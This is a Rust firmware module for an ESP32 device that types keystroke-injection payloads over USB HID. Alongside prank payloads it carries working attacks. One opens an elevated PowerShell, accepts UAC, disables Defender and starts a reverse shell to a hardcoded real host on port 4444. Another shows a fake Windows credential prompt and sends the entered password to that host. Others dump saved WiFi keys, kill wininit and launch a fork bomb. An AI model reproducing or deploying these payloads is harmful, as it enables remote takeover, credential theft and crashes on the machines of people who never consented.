//! BadUSB: keystroke-injection payloads over the USB HID keyboard.
//!
//! Parity reference: `src-arduino/hid/badusb.cpp` (`badUSBMenu`,
//! `showRunningScreen`, `typeSlow`, `runCommand`). All 14 payloads are ported
//! with their original delays, which are tuned for Windows hosts.
//!
//! The C2 host used by payloads 10 (reverse shell) and 11 (credential
//! snatcher) lives in one place ([`BADUSB_C2_HOST`] / [`BADUSB_C2_PORT`]) so it
//! can be pointed at a lab host without touching the payloads.
//!
//! Note on payload 10: the Arduino source embeds a pre-encoded
//! `-EncodedCommand` blob whose base64 decodes to bytes that are not valid
//! UTF-16 right where the inner gzip payload starts, so it cannot be replayed
//! verbatim. The Rust port builds the same intent - disable Defender realtime
//! monitoring plus a PowerShell reverse shell - from a script template at
//! runtime and encodes it as UTF-16LE base64, which also lets the host and
//! port be interpolated.

use esp_idf_hal::delay::FreeRtos;

use crate::apps::{App, AppCtx, AppResult};
use crate::drivers::buttons::debounce;
use crate::drivers::display::Display;
use crate::hal::usb_hid::{UsbHid, KEY_LEFT_ARROW, MOD_LEFT_GUI, MOD_NONE};

// ---------------------------------------------------------------------------
// Parameterised C2 endpoint (see CLAUDE.md "Confirm before porting")
// ---------------------------------------------------------------------------

/// Host used by the reverse-shell and credential-snatcher payloads.
///
/// Keep the original C2 by explicit decision (see docs/review.md item 5); the
/// constant exists so a lab build can repoint it without editing the payloads.
pub const BADUSB_C2_HOST: &str = "krolyxon.com";
/// TCP port for the reverse shell.
pub const BADUSB_C2_PORT: u16 = 4444;

// ---------------------------------------------------------------------------
// Running screen (parity: `showRunningScreen`)
// ---------------------------------------------------------------------------

/// The name shown while a payload runs (Arduino `showRunningScreen` name).
const RUN_NAMES: [&str; 14] = [
    "ORION Demo",
    "RickRoll",
    "Matrix",
    "Fake Terminal",
    "WiFi Recovery",
    "Fake Update",
    "Critical Error",
    "Glitch",
    "ASCII",
    "Hacker Typer",
    "Pwn Mode v2",
    "Vault Crack",
    "Ghost Mode",
    "System Stress",
];

// u8g2 XBM bitmaps from `showRunningScreen` (LSB-first, row padded).
#[rustfmt::skip]
static IMG_DOWNLOAD: [u8; 132] = [
    0x00, 0x00, 0x00, 0x0f, 0x00, 0x00, 0x00, 0x00, 0x80, 0x1f, 0x00, 0x00, 0x00, 0x80, 0xff, 0x1f,
    0x00, 0x00, 0x00, 0x80, 0xff, 0x1f, 0x00, 0x00, 0x00, 0x60, 0x80, 0x1f, 0x00, 0x00, 0x00, 0x60,
    0x00, 0x0f, 0x00, 0x00, 0x00, 0x18, 0x00, 0x00, 0x00, 0x00, 0x00, 0x18, 0x00, 0x00, 0x00, 0x02,
    0x00, 0x06, 0x00, 0x00, 0x00, 0x0e, 0x00, 0x06, 0x00, 0x00, 0x00, 0x3e, 0xff, 0xff, 0xff, 0xff,
    0xff, 0xff, 0xff, 0xff, 0xff, 0xff, 0xff, 0xff, 0x00, 0x60, 0x00, 0x00, 0x00, 0x3e, 0x00, 0x60,
    0x00, 0x00, 0x00, 0x0e, 0x00, 0x80, 0x01, 0x00, 0x00, 0x02, 0x00, 0x80, 0x01, 0x00, 0x00, 0x00,
    0x00, 0x00, 0x06, 0xf0, 0x03, 0x00, 0x00, 0x00, 0x06, 0xf0, 0x03, 0x00, 0x00, 0x00, 0xf8, 0xff,
    0x03, 0x00, 0x00, 0x00, 0xf8, 0xff, 0x03, 0x00, 0x00, 0x00, 0x00, 0xf0, 0x03, 0x00, 0x00, 0x00,
    0x00, 0xf0, 0x03, 0x00,
];

#[rustfmt::skip]
static IMG_SMILE: [u8; 63] = [
    0x0c, 0xc0, 0x00, 0x06, 0x80, 0x01, 0x07, 0x80, 0x03, 0xcf, 0xcf, 0x03, 0xff, 0xff, 0x03, 0xff,
    0xff, 0x03, 0xfe, 0xff, 0x01, 0xfe, 0xff, 0x01, 0xfe, 0xff, 0x01, 0xf7, 0xbf, 0x03, 0xe7, 0x9f,
    0x03, 0xc7, 0x8f, 0x03, 0x87, 0x87, 0x03, 0x8f, 0xc7, 0x03, 0xff, 0xff, 0x03, 0xfe, 0xff, 0x01,
    0xde, 0xef, 0x01, 0xbc, 0xf4, 0x00, 0x78, 0x78, 0x00, 0xf0, 0x3f, 0x00, 0xc0, 0x0f, 0x00,
];

/// Draw the "Running: <name>" screen and animate the progress bar over ~300 ms.
fn show_running_screen(d: &mut Display, name: &str) {
    d.clear();
    d.text(0, 15, "Running:");
    d.text(0, 30, name);
    d.frame(0, 45, 128, 10);

    d.bitmap(80, 2, 48, 22, &IMG_DOWNLOAD);
    d.bitmap(62, 1, 18, 21, &IMG_SMILE);
    d.flush();

    const DURATION: i32 = 5;
    for i in 0..=DURATION {
        d.fill_rect(1, 46, (i * 126 / DURATION) as u32, 8);
        d.flush();
        FreeRtos::delay_ms(50);
    }
}

// ---------------------------------------------------------------------------
// App
// ---------------------------------------------------------------------------

pub struct BadUsb {
    pub index: usize,
}

impl App for BadUsb {
    fn run(&mut self, ctx: &mut AppCtx) -> AppResult {
        let name = RUN_NAMES[self.index.min(RUN_NAMES.len() - 1)];
        show_running_screen(ctx.display, name);

        let mut hid = UsbHid::new();
        if !hid.install() {
            ctx.display.clear();
            ctx.display.text(0, 20, "USB HID failed");
            ctx.display.text(0, 40, "BACK to return");
            ctx.display.flush();
            wait_for_back(ctx);
            return AppResult::Back;
        }

        // Give the host time to enumerate before typing into nothing.
        if !hid.wait_mounted(5000) {
            ctx.display.clear();
            ctx.display.text(0, 20, "No USB host");
            ctx.display.text(0, 40, "BACK to return");
            ctx.display.flush();
            wait_for_back(ctx);
            return AppResult::Back;
        }

        run_payload(&mut hid, self.index);

        // Make sure no key is left down, then hand the USB pads back.
        hid.release_all();
        FreeRtos::delay_ms(150);
        hid.uninstall();

        FreeRtos::delay_ms(200);
        debounce();
        AppResult::Back
    }
}

/// Block until the operator presses BACK (or SELECT). Waits for the launch
/// press to be released first so a held button cannot fall straight through.
fn wait_for_back(ctx: &mut AppCtx) {
    while ctx.buttons.back() || ctx.buttons.select() {
        FreeRtos::delay_ms(20);
    }
    loop {
        if ctx.buttons.back() || ctx.buttons.select() {
            debounce();
            return;
        }
        FreeRtos::delay_ms(20);
    }
}

// ---------------------------------------------------------------------------
// Payloads (parity: `badUSBMenu`)
// ---------------------------------------------------------------------------

fn run_payload(hid: &mut UsbHid, index: usize) {
    match index {
        // ================= ORION DEMO =================
        0 => {
            hid.run_command("notepad");
            FreeRtos::delay_ms(2500);

            const ART: [&str; 6] = [
                r"  ____  _____  _____ ___ ___  _   _       ____  _____ ",
                r" / __ \|  __ \|_   _|_ _/ _ \| \ | |     |  _ \|  ___|",
                r"| |  | | |__) | | |  | | | | |  \| |_____| |_) | |_   ",
                r"| |  | |  _  /  | |  | | | | | . ` |_____|  _ <|  _|  ",
                r"| |__| | | \ \ _| |_ | | |_| | |\  |     | |_) | |    ",
                r" \____/|_|  \_\_____|___\___/|_| \_|     |____/|_|    ",
            ];
            for line in ART {
                hid.type_slow(line, 25);
                hid.enter();
            }

            hid.enter();

            const STATUS: [&str; 5] = [
                "[+] WIFI MODULE READY",
                "[+] BLE MODULE READY",
                "[+] SUBGHZ MODULE READY",
                "[+] NFC MODULE READY",
                "[+] HID ENGINE READY",
            ];
            for line in STATUS {
                hid.type_slow(line, 25);
                hid.enter();
            }
        }

        // ================= RICKROLL =================
        1 => {
            hid.run_command("cmd");
            FreeRtos::delay_ms(700);
            hid.type_slow("start https://www.youtube.com/watch?v=dQw4w9WgXcQ", 25);
            hid.enter();
        }

        // ================= MATRIX =================
        2 => {
            hid.run_command("cmd");
            FreeRtos::delay_ms(700);
            for line in [
                "color 0A",
                "mode con: cols=120 lines=40",
                ":A",
                "echo %random%%random%%random%%random%%random%",
                "goto A",
            ] {
                hid.type_slow(line, 25);
                hid.enter();
            }
        }

        // ================= FAKE TERMINAL =================
        3 => {
            hid.run_command("cmd");
            FreeRtos::delay_ms(700);
            for line in [
                "color 0A",
                "cls",
                "echo CONNECTING TO TARGET...",
                "echo BYPASSING FIREWALL...",
                "echo ACCESS GRANTED",
                "systeminfo",
            ] {
                hid.type_slow(line, 25);
                hid.enter();
            }
        }

        // ================= WIFI PASSWORD RECOVERY =================
        4 => {
            hid.run_command("cmd");
            FreeRtos::delay_ms(700);

            hid.type_slow("color 0A && mode con: cols=100 lines=30", 25);
            hid.enter();
            FreeRtos::delay_ms(200);

            hid.type_slow("echo [!] EXTRACTING SAVED WIFI PROFILES...", 25);
            hid.enter();
            FreeRtos::delay_ms(500);

            hid.type_slow(
                "for /f \"tokens=4,*\" %i in ('netsh wlan show profiles ^| findstr \
                 /C:\"All User Profile\"') do netsh wlan show profile name=\"%j\" \
                 key=clear | findstr /C:\"Key Content\" /C:\"SSID name\"",
                25,
            );
            hid.enter();

            hid.type_slow("echo. && echo [COMPLETE] Passwords listed above.", 25);
            hid.enter();
        }

        // ================= FAKE UPDATE =================
        5 => {
            hid.run_command("cmd");
            FreeRtos::delay_ms(700);
            hid.type_slow("start https://fakeupdate.net/win10u/", 25);
            hid.enter();
        }

        // ================= FAKE BSOD =================
        6 => {
            hid.run_command("powershell -c \"stop-process -name wininit -force\"");
        }

        // ================= GLITCH SCREEN =================
        7 => {
            hid.run_command("cmd");
            FreeRtos::delay_ms(700);
            for _ in 0..20 {
                for line in ["color 4F", "color 1F", "cls"] {
                    hid.type_slow(line, 25);
                    hid.enter();
                }
            }
        }

        // ================= ASCII SPAM =================
        8 => {
            hid.run_command("notepad");
            FreeRtos::delay_ms(2000);
            for _ in 0..15 {
                for line in [
                    "######### ORION-RF #########",
                    ">>> SIGNAL ACQUIRED <<<",
                    "[|||||||||||||||||||||||||]",
                ] {
                    hid.type_slow(line, 25);
                    hid.enter();
                }
                hid.enter();
            }
        }

        // ================= HACKER TYPER =================
        9 => {
            hid.run_command("cmd");
            FreeRtos::delay_ms(700);
            hid.type_slow("start https://hackertyper.net/", 25);
            hid.enter();
        }

        // ================= POWERSHELL REVERSE SHELL =================
        10 => payload_reverse_shell(hid),

        // ================= CREDENTIAL SNATCHER =================
        11 => {
            hid.run_command(&format!(
                "powershell -nop -W Hidden -c \"$cred = $host.ui.PromptForCredential(\
                 'Windows Security','Please authenticate to update your system \
                 credentials.','',''); $p = $cred.GetNetworkCredential().Password; \
                 $u = $cred.UserName; Invoke-WebRequest -Uri \
                 'http://{host}/log?u='+$u+'&p='+$p\"",
                host = BADUSB_C2_HOST,
            ));
        }

        // ================= DESKTOP GHOST =================
        12 => {
            hid.run_command(
                r#"powershell -nop -W Hidden -c "Add-Type -AssemblyName System.Windows.Forms; [System.Windows.Forms.SendKeys]::SendWait('{PRTSC}'); Start-Sleep -s 1; $path = '$env:TEMP\bg.png'; (Get-Clipboard -Format Image).Save($path); Set-ItemProperty -Path 'HKCU:\Control Panel\Desktop' -Name Wallpaper -Value $path; rundll32.exe user32.dll,UpdatePerUserSystemParameters;""#,
            );

            hid.type_slow(
                "reg add HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Explorer\\Advanced \
                 /v HideIcons /t REG_DWORD /d 1 /f && taskkill /f /im explorer.exe && \
                 start explorer.exe",
                25,
            );
            hid.enter();
        }

        // ================= FORK BOMB =================
        13 => {
            hid.run_command("cmd");
            FreeRtos::delay_ms(500);
            hid.type_slow("%0|%0", 25);
            hid.enter();
        }

        _ => {}
    }
}

/// Payload 10: elevated PowerShell that disables Defender and connects back to
/// [`BADUSB_C2_HOST`]:[`BADUSB_C2_PORT`]. The Arduino blob is corrupt (see the
/// module docs), so the script is rebuilt here and encoded at runtime.
fn payload_reverse_shell(hid: &mut UsbHid) {
    // 1. Open an elevated PowerShell prompt.
    hid.send(MOD_LEFT_GUI, &[0x15]); // Win+R
    FreeRtos::delay_ms(150);
    hid.release_all();
    FreeRtos::delay_ms(500);

    hid.type_slow("powershell Start-Process powershell -Verb runAs", 25);
    hid.enter();
    FreeRtos::delay_ms(2500); // wait for UAC

    // 2. Accept the UAC prompt without a mouse.
    hid.press(MOD_NONE, KEY_LEFT_ARROW);
    FreeRtos::delay_ms(200);
    hid.enter();
    FreeRtos::delay_ms(3000); // let the admin window load

    // 3. Disable realtime monitoring, then run the reverse shell.
    hid.type_slow(
        "powershell -ExecutionPolicy Bypass -WindowStyle Hidden -EncodedCommand ",
        25,
    );

    let encoded = base64_utf16le(&reverse_shell_script());
    hid.type_slow(&encoded, 25);
    hid.enter();
}

/// PowerShell script executed on the host. `__HOST__`/`__PORT__` are replaced
/// from the C2 constants; braces are left alone by using plain `replace`.
const REVERSE_SHELL_TEMPLATE: &str = concat!(
    "Set-MpPreference -DisableRealtimeMonitoring $true; ",
    "$c=New-Object System.Net.Sockets.TCPClient('__HOST__',__PORT__);",
    "$s=$c.GetStream();[byte[]]$b=0..65535|%{0};",
    "while(($i=$s.Read($b,0,$b.Length)) -ne 0){",
    "$d=(New-Object -TypeName System.Text.ASCIIEncoding).GetString($b,0,$i);",
    "$r=(iex $d 2>&1 | Out-String);",
    "$r2=$r+'PS '+(pwd).Path+'> ';",
    "$sb=([text.encoding]::ASCII).GetBytes($r2);",
    "$s.Write($sb,0,$sb.Length);$s.Flush()};$c.Close()"
);

fn reverse_shell_script() -> String {
    REVERSE_SHELL_TEMPLATE
        .replace("__HOST__", BADUSB_C2_HOST)
        .replace("__PORT__", &BADUSB_C2_PORT.to_string())
}

/// Base64 of a UTF-16LE string, as expected by `powershell -EncodedCommand`.
fn base64_utf16le(text: &str) -> String {
    let mut bytes = Vec::with_capacity(text.len() * 2);
    for unit in text.encode_utf16() {
        bytes.push((unit & 0x00FF) as u8);
        bytes.push((unit >> 8) as u8);
    }
    base64_encode(&bytes)
}

/// Minimal standard-alphabet base64 encoder (no extra dependency).
fn base64_encode(data: &[u8]) -> String {
    const TABLE: &[u8; 64] = b"ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/";

    let mut out = String::with_capacity((data.len() + 2) / 3 * 4);
    for chunk in data.chunks(3) {
        let b0 = chunk[0] as u32;
        let b1 = *chunk.get(1).unwrap_or(&0) as u32;
        let b2 = *chunk.get(2).unwrap_or(&0) as u32;
        let triple = (b0 << 16) | (b1 << 8) | b2;

        out.push(TABLE[(triple >> 18) as usize & 0x3F] as char);
        out.push(TABLE[(triple >> 12) as usize & 0x3F] as char);
        out.push(if chunk.len() > 1 {
            TABLE[(triple >> 6) as usize & 0x3F] as char
        } else {
            '='
        });
        out.push(if chunk.len() > 2 {
            TABLE[triple as usize & 0x3F] as char
        } else {
            '='
        });
    }
    out
}
